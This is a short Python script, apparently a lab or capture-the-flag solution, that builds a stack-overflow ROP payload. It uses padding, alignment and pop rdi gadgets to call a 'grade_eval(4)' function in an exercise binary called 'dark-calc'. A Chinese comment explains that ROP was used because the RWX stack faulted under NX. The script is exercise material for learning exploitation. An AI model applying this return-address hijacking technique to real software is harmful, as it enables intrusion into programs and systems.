#!/usr/bin/env python3
"""Task 2: dark-calc -> grade_eval(4).

本机实测：init_fixed_stack() 用 mmap(PROT_READ|WRITE|EXEC) 申请的固定栈页
在 WSL 内核下取指时触发 SIGSEGV（NX），因此改用返回地址劫持 + ROP 达成同样目标。
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

payload  = b"A" * 0x18
payload += p64(0x401C94)   # ret（栈对齐）
payload += p64(0x401C93)   # pop rdi; ret
payload += p64(4)          # rdi = 4  → grade_eval 打印 Hope A...
payload += p64(0x401A87)   # grade_eval
payload += p64(0x401880)   # exit@plt
payload += b"\n"

sys.stdout.buffer.write(payload)